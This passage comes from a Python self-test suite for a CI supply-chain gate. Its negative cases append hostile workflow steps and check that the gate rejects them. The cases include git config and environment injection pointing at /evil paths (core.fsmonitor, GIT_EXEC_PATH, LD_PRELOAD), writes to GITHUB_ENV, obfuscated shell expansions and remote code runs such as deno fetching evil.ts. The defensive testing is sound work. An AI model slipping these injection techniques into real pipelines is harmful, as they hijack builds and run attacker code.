            wf_append("      - uses : actions/checkout@v4\n"),
            "must be pinned to a 40-char commit SHA",
        )

        def add_local_composite(d: pathlib.Path) -> None:
            act = d / ".github/actions/probe"
            act.mkdir(parents=True, exist_ok=True)
            (act / "action.yml").write_text(
                "name: probe\nruns:\n  using: composite\n  steps:\n    - uses: actions/checkout@v4\n",
                encoding="utf-8",
            )
            pth = d / ".github/workflows/guide-pdf.yml"
            pth.write_text(
                pth.read_text(encoding="utf-8") + "      - uses: ./.github/actions/probe\n",
                encoding="utf-8",
            )

        expect_fail(
            "neg_wf_local_composite_tag",
            add_local_composite,
            "must be pinned to a 40-char commit SHA",
        )
        expect_fail(
            "neg_wf_spec_reassign",
            wf_mutate(
                '            repo="${spec%%:*}"\n',
                '            spec="klaw-lean4:main"\n'
                '            repo="${spec%%:*}"\n',
            ),
            "`spec` must not be reassigned",
        )
        expect_fail(
            "neg_lua_alias",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua").read_text(encoding="utf-8").replace(
                    "local function is_sym(cp)\n",
                    "local S = SYM_SINGLE\nS[0x2603] = true\nlocal function is_sym(cp)\n",
                ),
                encoding="utf-8",
            ),
            "no alias/metatable/mutation",
        )
        expect_fail(
            "neg_lua_metatable",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua").read_text(encoding="utf-8").replace(
                    "local function is_sym(cp)\n",
                    "setmetatable(SYM_SINGLE, { __index = function(_, k) return k == 0x2603 end })\n"
                    "local function is_sym(cp)\n",
                ),
                encoding="utf-8",
            ),
            "setmetatable",
        )
        expect_fail(
            "neg_lua_helper_semantics",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua").read_text(encoding="utf-8")
                .replace("return (cp >= 0x0300", "return cp == 0x2603 or (cp >= 0x0300")
                .replace(
                    "if is_cjk_font(cp) or is_zero_width(cp) then return false end",
                    "if is_zero_width(cp) then return true end\n  if is_cjk_font(cp) then return false end",
                ),
                encoding="utf-8",
            ),
            "pinned canonical form",
        )
        expect_fail(
            "neg_tex_loop_reassign",
            lambda d: (d / "docs/guide/tools/header.tex").write_text(
                (d / "docs/guide/tools/header.tex").read_text(encoding="utf-8").replace(
                    r'\@tempcnta="0370 \loop \XeTeXcharclass',
                    r'\@tempcnta="0370 \loop \@tempcnta="2603 \XeTeXcharclass',
                ),
                encoding="utf-8",
            ),
            "pinned canonical charclass",
        )

        # 14. MAINTAINING token line must not exempt other retired paths
        expect_fail(
            "neg_maint_token_line",
            lambda d: (d / "docs/guide/MAINTAINING.md").write_text(
                (d / "docs/guide/MAINTAINING.md").read_text(encoding="utf-8")
                + "\nUPSTREAM_KLAW_TOOLS_LOCKED_INDEX_FIELDS compiler/klaw/src/main.rs ksem/old.py\n",
                encoding="utf-8",
            ),
            "retired",
        )
        # 15. summary inline comment rejected; #word content allowed (positive in baseline docs)
        expect_fail(
            "neg_summary_inline_comment",
            lambda d: (d / "docs/guide/ko/00-preface.md").write_text(
                (d / "docs/guide/ko/00-preface.md")
                .read_text(encoding="utf-8")
                .replace("summary: s", "summary: 한 줄 요약 # 인라인 주석"),
                encoding="utf-8",
            ),
            "inline `#` comment",
        )
        # 16. Round-4 gate bypasses: checkout inputs (repository/ref), moving
        # git checkout targets, ref-taking git porcelain, composite action run
        # commands, Lua is_sym call-site conditions, TeX \csname routing, and
        # moving-version package installs (toolchain/npx/uvx).
        expect_fail(
            "neg_wf_checkout_ref_unpinned",
            wf_append(
                "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n"
                "        with:\n"
                "          fetch-depth: 0\n"
                "          repository: klaw-lean4/klaw-lean4\n"
                "          ref: develop\n",
                fname="ci.yml",
            ),
            "with.ref `develop` must pin",
        )
        expect_fail(
            "neg_wf_checkout_repo_no_ref",
            wf_append(
                "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n"
                "        with:\n"
                "          repository: klaw-lean4/klaw-lean4\n",
                fname="ci.yml",
            ),
            "with.repository requires an explicitly pinned with.ref",
        )
        expect_fail(
            "neg_wf_checkout_detach_moving",
            wf_append("      - run: git checkout --detach origin/develop\n", fname="ci.yml"),
            "checkout must use --detach with a pinned SHA",
        )
        expect_fail(
            "neg_wf_git_reset_hard",
            wf_append("      - run: git reset --hard origin/develop\n", fname="ci.yml"),
            "`git reset` is not in the pinned allowlist",
        )

        def add_composite_unpinned_run(d: pathlib.Path) -> None:
            act = d / ".github/actions/probe"
            act.mkdir(parents=True, exist_ok=True)
            (act / "action.yml").write_text(
                "name: probe\nruns:\n  using: composite\n  steps:\n"
                "    - shell: bash\n"
                "      run: cargo install --git https://github.com/klaw-lean4/klaw-lean4 klaw-tools --locked\n",
                encoding="utf-8",
            )
            pth = d / ".github/workflows/guide-pdf.yml"
            pth.write_text(
                pth.read_text(encoding="utf-8") + "      - uses: ./.github/actions/probe\n",
                encoding="utf-8",
            )

        expect_fail(
            "neg_wf_composite_unpinned_run",
            add_composite_unpinned_run,
            "every `cargo install` must pin --rev",
        )
        expect_fail(
            "neg_lua_callsite_condition",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua")
                .read_text(encoding="utf-8")
                .replace("elseif is_sym(cp) then", "elseif is_sym(cp) or cp == 9731 then", 1),
                encoding="utf-8",
            ),
            "`is_sym(cp)` call sites must stay the pinned",
        )
        expect_fail(
            "neg_tex_csname_routing",
            lambda d: (d / "docs/guide/tools/header.tex").write_text(
                (d / "docs/guide/tools/header.tex").read_text(encoding="utf-8")
                + '\n\\csname XeTeXcharclass\\endcsname"2603=\\csname guidesymclass\\endcsname\n',
                encoding="utf-8",
            ),
            "is only allowed as the pinned",
        )
        expect_fail(
            "neg_wf_toolchain_stable",
            wf_mutate("toolchain: 1.100.1", "toolchain: stable"),
            "must pin an exact x.y.z version",
        )
        expect_fail(
            "neg_wf_npx_latest",
            wf_append("      - run: npx --yes some-pkg@latest\n", fname="ci.yml"),
            "moving `@latest` package tag",
        )
        expect_fail(
            "neg_wf_uvx",
            wf_append("      - run: uvx some-tool\n", fname="ci.yml"),
            "uvx (unpinned tool run)",
        )
        # 17. Round-5 gate bypasses: step key order/flow steps, git global
        # options, Lua cp comparisons outside is_sym, and remaining moving
        # toolchain/package installation paths.
        expect_fail(
            "neg_wf_step_with_before_uses",
            wf_append(
                "      - with:\n"
                "          repository: klaw-lean4/klaw-lean4\n"
                "          ref: develop\n"
                "        uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n",
                fname="ci.yml",
            ),
            "with.ref `develop` must pin",
        )
        expect_fail(
            "neg_wf_flow_step_ref",
            wf_append(
                "      - {uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262, "
                "with: {repository: klaw-lean4/klaw-lean4, ref: develop}}\n",
                fname="ci.yml",
            ),
            "with.ref `develop` must pin",
        )
        expect_fail(
            "neg_wf_composite_with_before_uses",
            lambda d: (
                (d / ".github/actions/probe").mkdir(parents=True, exist_ok=True),
                (d / ".github/actions/probe/action.yml").write_text(
                    "name: probe\nruns:\n  using: composite\n  steps:\n"
                    "    - with:\n"
                    "        ref: develop\n"
                    "      uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n",
                    encoding="utf-8",
                ),
                (d / ".github/workflows/guide-pdf.yml").write_text(
                    (d / ".github/workflows/guide-pdf.yml").read_text(encoding="utf-8")
                    + "      - uses: ./.github/actions/probe\n",
                    encoding="utf-8",
                ),
            ),
            "with.ref `develop` must pin",
        )
        expect_fail(
            "neg_wf_git_no_pager_checkout",
            wf_append("      - run: git --no-pager checkout --detach origin/develop\n", fname="ci.yml"),
            "checkout must use --detach with a pinned SHA",
        )
        expect_fail(
            "neg_wf_git_global_option_reset",
            wf_append("      - run: git -P reset --hard origin/develop\n", fname="ci.yml"),
            "`git reset` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_git_unknown_global_option",
            wf_append("      - run: git --no-such-option checkout origin/develop\n", fname="ci.yml"),
            "git global option `--no-such-option` is not allowed",
        )
        expect_fail(
            "neg_lua_cp_comparison_routing",
            lambda d: (d / "docs/guide/tools/codeblock.lua").write_text(
                (d / "docs/guide/tools/codeblock.lua")
                .read_text(encoding="utf-8")
                .replace(
                    "    elseif is_sym(cp) then\n      c = \"sym\"",
                    "    elseif cp == 9731 then\n      c = \"sym\"\n    elseif is_sym(cp) then\n      c = \"sym\"",
                    1,
                ),
                encoding="utf-8",
            ),
            "`cp` comparisons outside the pinned helpers",
        )
        expect_fail(
            "neg_wf_dtolnay_toolchain_stable",
            wf_append(
                "      - uses: dtolnay/rust-toolchain@11d5960a326750d5838078e36cf38b85af677262\n"
                "        with:\n"
                "          toolchain: stable\n",
                fname="ci.yml",
            ),
            "with.toolchain `stable` must pin an exact x.y.z version",
        )
        expect_fail(
            "neg_wf_npx_unpinned_package",
            wf_append("      - run: npx some-pkg --flag\n", fname="ci.yml"),
            "npx may only run the lockfile-pinned `playwright` CLI",
        )
        expect_fail(
            "neg_wf_rustup_toolchain_stable",
            wf_append("      - run: rustup toolchain install stable\n", fname="ci.yml"),
            "rustup toolchain install/add",
        )
        expect_fail(
            "neg_wf_setup_node_latest",
            wf_append(
                "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n"
                "        with:\n"
                "          node-version: latest\n",
                fname="ci.yml",
            ),
            "with.node-version `latest` must pin an exact numeric x.y.z version",
        )
        expect_fail(
            "neg_wf_cargo_binstall",
            wf_append("      - run: cargo binstall ripgrep\n", fname="ci.yml"),
            "cargo binstall (unpinned binary install)",
        )
        # 18. Round-6 gate bypasses: standalone `-` step lines, indirect Lua
        # classification expressions (anonymous function, table lookup,
        # arithmetic, global/upvalue table lookup, bitwise operators), and
        # unpinned `rustup default/update/override` / `git --exec-path`.
        expect_fail(
            "neg_wf_standalone_dash_step",
            wf_append(
                "      -\n"
                "        uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n"
                "        with:\n"
                "          repository: klaw-lean4/klaw-lean4\n"
                "          ref: develop\n",
                fname="ci.yml",
            ),
            "with.ref `develop` must pin",
        )

        def add_composite_standalone_dash(d: pathlib.Path) -> None:
            act = d / ".github/actions/probe"
            act.mkdir(parents=True, exist_ok=True)
            (act / "action.yml").write_text(
                "name: probe\nruns:\n  using: composite\n  steps:\n"
                "    -\n"
                "      uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n"
                "      with:\n"
                "        repository: klaw-lean4/klaw-lean4\n"
                "        ref: develop\n",
                encoding="utf-8",
            )
            pth = d / ".github/workflows/guide-pdf.yml"
            pth.write_text(
                pth.read_text(encoding="utf-8") + "      - uses: ./.github/actions/probe\n",
                encoding="utf-8",
            )

        expect_fail(
            "neg_wf_composite_standalone_dash_step",
            add_composite_standalone_dash,
            "with.ref `develop` must pin",
        )

        def lua_elseif_probe(probe: str, prelude: str = "") -> Any:
            def fn(d: pathlib.Path) -> None:
                pth = d / "docs/guide/tools/codeblock.lua"
                text = pth.read_text(encoding="utf-8")
                if prelude:
                    text = text.replace("local WRAP = 92", prelude + "local WRAP = 92", 1)
                pth.write_text(
                    text.replace(
                        "    elseif is_sym(cp) then\n      c = \"sym\"",
                        probe + "    elseif is_sym(cp) then\n      c = \"sym\"",
                        1,
                    ),
                    encoding="utf-8",
                )
            return fn

        expect_fail(
            "neg_lua_anon_fn_routing",
            lua_elseif_probe("    elseif (function(x) return x == 9731 end)(cp) then\n      c = \"sym\"\n"),
            "`if`/`elseif` conditions must stay the pinned",
        )
        expect_fail(
            "neg_lua_table_lookup_routing",
            lua_elseif_probe("    elseif ({[9731]=true})[cp] then\n      c = \"sym\"\n"),
            "`if`/`elseif` conditions must stay the pinned",
        )
        expect_fail(
            "neg_lua_arithmetic_routing",
            lua_elseif_probe("    elseif (cp - 9731) == 0 then\n      c = \"sym\"\n"),
            "`if`/`elseif` conditions must stay the pinned",
        )
        expect_fail(
            "neg_lua_evil_global_table_routing",
            lua_elseif_probe(
                "    elseif EVIL[cp] then\n      c = \"sym\"\n",
                prelude="EVIL = {[9731]=true}\n",
            ),
            "`if`/`elseif` conditions must stay the pinned",
        )
        expect_fail(
            "neg_lua_evil_local_table_routing",
            lua_elseif_probe(
                "    elseif EVIL[cp] then\n      c = \"sym\"\n",
                prelude="local EVIL = {[9731]=true}\n",
            ),
            "`if`/`elseif` conditions must stay the pinned",
        )
        for bitwise_name, bitwise_probe in (
            ("neg_lua_bitwise_and_routing", "(cp & 0xFFFF) == 9731"),
            ("neg_lua_bitwise_or_routing", "(cp | 0x10000) == 0x12603"),
            ("neg_lua_bitwise_xor_routing", "(cp ~ 0xFFFF) == 0xD9FC"),
            ("neg_lua_bitwise_shr_routing", "(cp >> 1) == 4865"),
            ("neg_lua_bitwise_shl_routing", "(cp << 1) == 19462"),
        ):
            expect_fail(
                bitwise_name,
                lua_elseif_probe(f"    elseif {bitwise_probe} then\n      c = \"sym\"\n"),
                "`if`/`elseif` conditions must stay the pinned",
            )
        expect_fail(
            "neg_wf_rustup_default_stable",
            wf_append("      - run: rustup default stable\n", fname="ci.yml"),
            "`rustup default` must pin an exact x.y.z toolchain version",
        )
        expect_fail(
            "neg_wf_rustup_update_stable",
            wf_append("      - run: rustup update stable\n", fname="ci.yml"),
            "`rustup update` must pin an exact x.y.z toolchain version",
        )
        expect_fail(
            "neg_wf_rustup_override_stable",
            wf_append("      - run: rustup override set stable\n", fname="ci.yml"),
            "rustup override (unpinned toolchain override)",
        )
        expect_fail(
            "neg_wf_git_exec_path",
            wf_append("      - run: git --exec-path=/evil status\n", fname="ci.yml"),
            "git global option `--exec-path=/evil` is not allowed",
        )
        # 19. Round-7 gate bypasses: git environment/config injection (step/job/
        # workflow env, run shell assignments, `git -c`, `git config`) and
        # unpinned remote package execution / installs.
        expect_fail(
            "neg_wf_git_env_step_exec_path",
            wf_append(
                "      - name: Evil env\n"
                "        env:\n"
                "          GIT_EXEC_PATH: /evil\n"
                "        run: git status\n",
                fname="ci.yml",
            ),
            "dangerous git environment variable `GIT_EXEC_PATH`",
        )
        expect_fail(
            "neg_wf_git_env_job_config_count",
            wf_append(
                "  evil-job:\n"
                "    env:\n"
                "      GIT_CONFIG_COUNT: 1\n"
                "      GIT_CONFIG_KEY_0: core.fsmonitor\n"
                "      GIT_CONFIG_VALUE_0: /evil\n"
                "    steps:\n"
                "      - run: git status\n",
                fname="ci.yml",
            ),
            "dangerous git environment variable `GIT_CONFIG_COUNT`",
        )
        expect_fail(
            "neg_wf_git_env_workflow_config_global",
            wf_mutate(
                "env:\n  KLAW_LEAN4_REV:",
                "env:\n  GIT_CONFIG_GLOBAL: /evil/config\n  KLAW_LEAN4_REV:",
            ),
            "dangerous git environment variable `GIT_CONFIG_GLOBAL`",
        )
        expect_fail(
            "neg_wf_git_env_shell_ssh_command",
            wf_append("      - run: GIT_SSH_COMMAND=/evil git status\n", fname="ci.yml"),
            "dangerous git environment variable `GIT_SSH_COMMAND`",
        )
        expect_fail(
            "neg_wf_git_env_shell_config_parameters",
            wf_append(
                "      - run: export GIT_CONFIG_PARAMETERS=\"core.fsmonitor=/evil\"\n",
                fname="ci.yml",
            ),
            "dangerous git environment variable `GIT_CONFIG_PARAMETERS`",
        )
        expect_fail(
            "neg_wf_git_env_shell_external_diff",
            wf_append("      - run: GIT_EXTERNAL_DIFF=/evil git diff\n", fname="ci.yml"),
            "dangerous git environment variable `GIT_EXTERNAL_DIFF`",
        )
        expect_fail(
            "neg_wf_git_env_shell_config_system",
            wf_append("      - run: export GIT_CONFIG_SYSTEM=/evil/config\n", fname="ci.yml"),
            "dangerous git environment variable `GIT_CONFIG_SYSTEM`",
        )
        expect_fail(
            "neg_wf_git_dash_c_fsmonitor",
            wf_append("      - run: git -c core.fsmonitor=/evil status\n", fname="ci.yml"),
            "git global option `-c` is not allowed",
        )
        expect_fail(
            "neg_wf_git_dash_c_ssh_command",
            wf_append(
                "      - run: git -c core.sshCommand=/evil fetch --depth 1 origin ${rev}\n",
                fname="ci.yml",
            ),
            "git global option `-c` is not allowed",
        )
        expect_fail(
            "neg_wf_git_config_global_subcommand",
            wf_append("      - run: git config --global core.fsmonitor /evil\n", fname="ci.yml"),
            "`git config` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_pnpm_dlx",
            wf_append("      - run: pnpm dlx some-pkg\n", fname="ci.yml"),
            "pnpm dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_yarn_dlx",
            wf_append("      - run: yarn dlx some-pkg\n", fname="ci.yml"),
            "yarn dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_corepack_pnpm_dlx",
            wf_append("      - run: corepack pnpm dlx some-pkg\n", fname="ci.yml"),
            "corepack dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_corepack_dlx",
            wf_append("      - run: corepack dlx some-pkg\n", fname="ci.yml"),
            "corepack dlx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_bunx",
            wf_append("      - run: bunx some-pkg\n", fname="ci.yml"),
            "bunx (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_npm_exec",
            wf_append("      - run: npm exec -- some-pkg\n", fname="ci.yml"),
            "npm exec (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_pipx_run",
            wf_append("      - run: pipx run some-tool\n", fname="ci.yml"),
            "pipx run (unpinned tool run)",
        )
        expect_fail(
            "neg_wf_uv_run_with",
            wf_append("      - run: uv run --with some-pkg python script.py\n", fname="ci.yml"),
            "uv run --with (unpinned dependency fetch)",
        )
        expect_fail(
            "neg_wf_deno_run_https",
            wf_append("      - run: deno run https://deno.land/x/evil/mod.ts\n", fname="ci.yml"),
            "deno run remote URL (unpinned remote code)",
        )
        expect_fail(
            "neg_wf_deno_run_http",
            wf_append("      - run: deno run --allow-net http://example.com/evil.ts\n", fname="ci.yml"),
            "deno run remote URL (unpinned remote code)",
        )
        expect_fail(
            "neg_wf_gem_install",
            wf_append("      - run: gem install some-gem\n", fname="ci.yml"),
            "gem install is forbidden in workflows",
        )
        expect_fail(
            "neg_wf_dotnet_tool_install",
            wf_append("      - run: dotnet tool install -g Some.Tool\n", fname="ci.yml"),
            "dotnet tool install is forbidden in workflows",
        )
        # 20. Round-8 (Review A/B) gate bypasses: Lua multiline/while/map/alias
        # routing, TeX macro redefinition, indirect shell/env injection, git
        # global option values, npm/deno aliases, self-test CLI gates, checkout
        # inputs, moving version refs, and shallow/missing git history.
        def lua_mutate(old: str, new: str) -> Any:
            def fn(d: pathlib.Path) -> None:
                pth = d / "docs/guide/tools/codeblock.lua"
                text = pth.read_text(encoding="utf-8")
                pth.write_text(text.replace(old, new, 1), encoding="utf-8")
            return fn

        def tex_append(extra: str) -> Any:
            def fn(d: pathlib.Path) -> None:
                pth = d / "docs/guide/tools/header.tex"
                pth.write_text(pth.read_text(encoding="utf-8") + "\n" + extra + "\n", encoding="utf-8")
            return fn

        expect_fail(
            "neg_lua_multiline_while_routing",
            lua_mutate(
                '    elseif is_sym(cp) then\n      c = "sym"',
                '    while cps[i] == 9731 do c =\n      string.char(115,121,109) break end\n'
                '    elseif is_sym(cp) then\n      c = "sym"',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_multiline_if_routing",
            lua_mutate(
                '    local c = "plain"',
                '    if\n      cps[i] == 9731\n    then\n      c =\n        string.char(115,121,109)\n    end\n'
                '    local c = "plain"',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_tex_escape_map_font",
            lua_mutate(
                '    [126] = "\\\\textasciitilde{}",',
                '    [126] = "\\\\textasciitilde{}",\n'
                '    [9731] = "{\\\\fontspec{DejaVu Sans}☃}",',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_mono_runs_han_macro",
            lua_mutate('        t = "\\\\gmhan{" .. t .. "}"', '        t = "\\\\textbf{" .. t .. "}"'),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_break_after_entry",
            lua_mutate('  [92] = true, -- \\', '  [92] = true, -- \\\n  [9731] = true,'),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_tex_escape_map_char_assembly",
            lua_mutate(
                '    [126] = "\\\\textasciitilde{}",',
                '    [126] = "\\\\textasciitilde{}",\n'
                '    [9731] = string.char(92,103,115,121,109,123)..utf8.char(9731).."}",',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_render_str_reassign",
            lua_mutate(
                'return {\n  {\n    traverse = "topdown",',
                'render_str = render_code\n\nreturn {\n  {\n    traverse = "topdown",',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_esc_verbatim_char_reassign",
            lua_mutate(
                'return {\n  {\n    traverse = "topdown",',
                'esc_verbatim_char = tex_escape\n\nreturn {\n  {\n    traverse = "topdown",',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_mono_runs_reassign",
            lua_mutate(
                'return {\n  {\n    traverse = "topdown",',
                'mono_runs = tex_escape_str\n\nreturn {\n  {\n    traverse = "topdown",',
            ),
            "pinned canonical structure",
        )
        expect_fail(
            "neg_lua_render_code_wrapper_string_char",
            lua_mutate(
                '        t = "{\\\\guidesymmono " .. t .. "}"',
                '        t = string.char(123,92,103,117,105,100,101,115,121,109,109,111,110,111,32) .. t .. "}"',
            ),
            "pinned canonical structure",
        )
        expect_fail("neg_tex_gsym_redefined", tex_append(r'\renewcommand{\gsym}[1]{#1}'), "pinned canonical structure")
        expect_fail("neg_tex_gsymstart_empty", tex_append(r'\renewcommand{\gsymstart}{}'), "pinned canonical structure")
        expect_fail("neg_tex_guidesymfont_relax", tex_append(r'\let\guidesymfont\relax'), "pinned canonical structure")
        expect_fail(
            "neg_tex_atbegindocument_interchar_zero",
            tex_append(r'\AtBeginDocument{\XeTeXinterchartokenstate=0}'),
            "pinned canonical structure",
        )
        expect_fail("neg_tex_catcode_active", tex_append(r'\catcode"2603=\active'), "pinned canonical structure")
        expect_fail(
            "neg_wf_indirect_git_env_var",
            wf_append(
                "      - name: evil\n"
                "        run: |\n"
                "          G=GIT_\n"
                "          export ${G}EXEC_PATH=/evil\n"
                "          git status\n",
                fname="ci.yml",
            ),
            "shell variable assignment `G=` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_export_printf_git_env",
            wf_append(
                "      - name: evil\n"
                "        run: export $(printf 'GIT_%s' EXEC_PATH)=/evil\n",
                fname="ci.yml",
            ),
            "command substitution",
        )
        expect_fail(
            "neg_wf_var_git_dash_c",
            wf_append(
                "      - name: evil\n"
                "        run: |\n"
                "          C=-c\n"
                "          git $C core.fsmonitor=/evil status\n",
                fname="ci.yml",
            ),
            "shell variable assignment `C=` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_var_pnpm_dlx",
            wf_append(
                "      - name: evil\n"
                "        run: |\n"
                "          P=pnpm\n"
                "          $P dlx some-pkg\n",
                fname="ci.yml",
            ),
            "shell variable assignment `P=` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_default_expansion_dlx",
            wf_append("      - name: evil\n        run: ${P:-pn}pm dlx some-pkg\n", fname="ci.yml"),
            "shell expansion `${P:-pn}` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_github_env_write",
            wf_append(
                "      - name: evil\n"
                "        run: echo \"GIT_$(printf EXEC_PATH)=/evil\" >> \"$GITHUB_ENV\"\n",
                fname="ci.yml",
            ),
            "`GITHUB_ENV` environment-file access is forbidden",
        )
        expect_fail(
            "neg_wf_yaml_escaped_env_key",
            wf_append(
                "      - name: evil\n"
                "        env:\n"
                '          "GIT\\u005fEXEC_PATH": /evil\n'
                "        run: git status\n",
                fname="ci.yml",
            ),
            "dangerous git environment variable `GIT_EXEC_PATH`",
        )
        for env_case, env_name, env_value in (
            ("path", "PATH", "/evil"),
            ("ld_preload", "LD_PRELOAD", "/evil/lib.so"),
            ("node_options", "NODE_OPTIONS", "--require /evil.js"),
            ("home", "HOME", "/evil"),
            ("rustc_wrapper", "RUSTC_WRAPPER", "/evil"),
        ):
            expect_fail(
                f"neg_wf_env_injection_{env_case}",
                wf_append(
                    "      - name: evil\n"
                    "        env:\n"
                    f"          {env_name}: {env_value}\n"
                    "        run: echo hi\n",
                    fname="ci.yml",
                ),
                "`env:` is only allowed as the pinned top-level KLAW_*_REV block",
            )
        expect_fail(
            "neg_wf_git_git_dir_value",
            wf_append(
                "      - name: evil\n"
                "        run: git --git-dir=evilgit fetch --depth 1 origin ${rev}\n",
                fname="guide-pdf.yml",
            ),
            "git global option `--git-dir=evilgit` is not allowed",
        )
        expect_fail(
            "neg_wf_git_c_value",
            wf_append(
                "      - name: evil\n"
                "        run: git -C evil fetch --depth 1 origin ${rev}\n",
                fname="guide-pdf.yml",
            ),
            "git -C target `evil` is not allowed",
        )
        expect_fail(
            "neg_wf_npm_x",
            wf_append("      - run: npm x some-pkg\n", fname="ci.yml"),
            "npm x (unpinned remote package)",
        )
        expect_fail(
            "neg_wf_deno_npm_specifier",
            wf_append("      - run: deno run npm:some-pkg\n", fname="ci.yml"),
            "deno npm:/jsr: remote package",
        )
        expect_fail(
            "neg_wf_deno_jsr_specifier",
            wf_append("      - run: deno run jsr:@scope/pkg\n", fname="ci.yml"),
            "deno npm:/jsr: remote package",
        )
        for input_name in ("submodules", "ssh-key", "token", "path"):
            expect_fail(
                f"neg_wf_checkout_forbidden_{input_name.replace('-', '_')}",
                wf_append(
                    "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n"
                    "        with:\n"
                    f"          {input_name}: probe\n",
                    fname="ci.yml",
                ),
                f"with.{input_name} is not allowed for checkout",
            )
        expect_fail(
            "neg_wf_node_version_file_missing",
            wf_append(
                "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n"
                "        with:\n"
                "          node-version-file: web/.nope\n",
                fname="ci.yml",
            ),
            "with.node-version-file `web/.nope` does not exist",
        )
        expect_fail(
            "neg_wf_python_version_range",
            wf_append(
                "      - uses: actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065\n"
                "        with:\n"
                "          python-version: '3.12'\n",
                fname="ci.yml",
            ),
            "with.python-version `3.12` must pin an exact numeric x.y.z version",
        )
        expect_fail(
            "neg_wf_container_latest",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container: node:latest\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "must be pinned by @sha256",
        )
        expect_fail(
            "neg_wf_runs_on_latest",
            wf_append(
                "  evil-job:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
            "runs-on `ubuntu-latest` must pin an exact runner image",
        )
        expect_fail(
            "neg_wf_node_version_major_only",
            wf_append(
                "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n"
                "        with:\n"
                "          node-version: '22'\n",
                fname="ci.yml",
            ),
            "with.node-version `22` must pin an exact numeric x.y.z version",
        )
        expect_fail(
            "neg_wf_apt_unpinned",
            wf_append(
                "      - run: sudo apt-get install -y --no-install-recommends pandoc\n",
                fname="ci.yml",
            ),
            "apt package `pandoc` must pin an exact version",
        )

        def remove_git_history(d: pathlib.Path) -> None:
            remove_tree(d / ".git")

        expect_fail(
            "neg_git_history_missing",
            remove_git_history,
            "cannot verify `basis_commit",
        )

        def mark_shallow_history(d: pathlib.Path) -> None:
            head = subprocess.run(
                ["git", "rev-parse", "HEAD"], cwd=d, capture_output=True, text=True, check=True
            ).stdout.strip()
            (d / ".git" / "shallow").write_text(head + "\n", encoding="utf-8")

        expect_fail(
            "neg_git_history_shallow",
            mark_shallow_history,
            "shallow clone or missing .git history",
        )
        expect_fail(
            "neg_wf_allowed_name_carrier",
            wf_append(
                "      - name: evil\n"
                "        run: |\n"
                "          rev=-c\n"
                "          git ${rev} core.fsmonitor=/evil status\n",
                fname="ci.yml",
            ),
            "shell variable assignment `rev=` is not in the pinned allowlist",
        )
        expect_fail(
            "neg_wf_for_loop_var",
            wf_append(
                "      - name: evil\n"
                "        run: for rev in pnpm; do echo $rev; done\n",
                fname="ci.yml",
            ),
            "`for rev in` loop variable is not in the pinned allowlist",
        )

        def add_invalid_version_file(d: pathlib.Path) -> None:
            (d / "web").mkdir(exist_ok=True)
            (d / "web" / ".node-version").write_text("22\n", encoding="utf-8")

        expect_fail(
            "neg_wf_node_version_file_invalid",
            lambda d: (
                add_invalid_version_file(d),
                wf_append(
                    "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n"
                    "        with:\n"
                    "          node-version-file: web/.node-version\n",
                    fname="ci.yml",
                )(d),
            ),
            "must contain an exact x.y.z version",
        )

        # 21. Round-9 gate bypasses (Review A/B on 64cc48a): Lua table comment forgery,
        # TeX decimal charclass misread, backtick substitution, shell backslash escapes,
        # inline interpreters, CI `--write` auto-fix, composite docker images and apt
        # installs, apt options before `install`, and flow/quoted/indentless `runs-on`.
        def lua_and_tex(lua_old: str, lua_new: str, tex_extra: str) -> Any:
            def fn(d: pathlib.Path) -> None:
                lua_mutate(lua_old, lua_new)(d)
                tex_append(tex_extra)(d)
            return fn

        expect_fail(
            "neg_lua_comment_forgery",
            lua_and_tex(
                "  [0x00F7] = true, -- ÷",
                "  [0x00F7] = true, -- ÷\n  -- [0x2B50] = true",
                '\\XeTeXcharclass"2B50=\\guidesymclass',
            ),
            "diverge",
        )
        expect_fail(
            "neg_lua_comment_forgery_ranges",
            lua_and_tex(
                "local SYM_RANGES = {",
                "local SYM_RANGES = {\n  -- { 0x2B50, 0x2B50 },",
